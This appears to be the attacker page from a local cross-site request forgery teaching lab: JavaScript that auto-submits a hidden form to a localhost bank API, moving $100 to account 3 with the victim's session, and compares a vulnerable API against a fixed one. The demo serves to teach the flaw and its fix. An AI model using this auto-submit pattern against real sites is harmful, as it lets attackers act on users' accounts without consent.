// Malicious page: abuses the victim's open bank session.
// Only two targets exist: ?target=fixed points at the fixed API
const fixed = new URLSearchParams(location.search).get('target') === 'fixed';
const API = fixed ? 'http://localhost:8081' : 'http://localhost:8080';
const loot = document.querySelector('#loot');
document.querySelector('#csrf').action = `${API}/api/transfers`;

// CSRF: the attacker can ACT on the victim's behalf.
document.querySelector('#claim').addEventListener('click', () => {
  document.querySelector('#csrf').submit();
  const target = fixed ? 'API corregida (localhost:8081)' : 'API vulnerable (localhost:8080)';
  loot.textContent = `Envié una transferencia de $100 a la cuenta 3 con la sesión de la víctima, a la ${target}.\n\nEsta página no puede leer la respuesta del banco: comprueba el saldo.`;
});

// The lab loads this page in a frame, so the attack really comes from this origin
const LAB = 'http://localhost:3000';
const auto = new URLSearchParams(location.search).get('auto');
const report = (text) => window.parent.postMessage(text, LAB);

if (auto === 'csrf') {
  document.querySelector('iframe').addEventListener('load', () => report('sent'));
  document.querySelector('#csrf').submit();
}
